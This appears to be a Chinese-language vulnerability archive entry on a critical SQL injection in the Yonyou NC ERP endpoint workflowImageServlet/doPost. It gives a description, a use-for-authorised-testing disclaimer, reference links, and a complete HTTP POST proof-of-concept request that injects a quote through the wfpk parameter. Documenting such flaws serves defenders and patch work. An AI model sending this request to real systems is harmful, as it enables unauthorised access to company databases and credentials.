---
title: 用友 NC /portal/pt/servlet/workflowImageServlet/doPost SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友NC
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/yvBt9zmfNrgPmPPsjJpK8Cmk2flhrzJW0ZiI5CPMAqTCldEetdVB5Ogm2gNEXmSkatfk9mAWmd8u15Pm4DYluAqCB_AsYC2n-6Ue19SdVrSKeR1bEOcFRvNpKloU
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/0day404/HV-2024-POC/blob/main/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 用友 NC /portal/pt/servlet/workflowImageServlet/doPost SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yvBt9zmfNrgPmPPsjJpK8Cmk2flhrzJW0ZiI5CPMAqTCldEetdVB5Ogm2gNEXmSkatfk9mAWmd8u15Pm4DYluAqCB_AsYC2n-6Ue19SdVrSKeR1bEOcFRvNpKloU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

用友NC是一套企业资源规划（ERP）系统，旨在帮助企业提高运营效率、优化资源利用和提升管理水平。该漏洞存在于用友NC系统的 /portal/pt/servlet/workflowImageServlet/doPost 接口中，攻击者可以通过构造恶意的SQL语句，获取数据库中的敏感信息（如管理员密码、用户个人信息），甚至在高权限情况下向服务器写入恶意代码，进一步获取系统权限。

## PoC

```http
POST /portal/pt/servlet/workflowImageServlet/doPost?pageId=login HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 18
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:131.0) Gecko/20100101 Firefox/131.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0

wfpk=1'&proInsPk=t
```

独立文件：[`pocs/2026/2026_用友-nc-portal-pt-servlet-workflowimageservlet-dopost-sql-注入漏洞.http`](../../pocs/2026/2026_用友-nc-portal-pt-servlet-workflowimageservlet-dopost-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/0day404/HV-2024-POC/blob/main/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-workflowImageServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
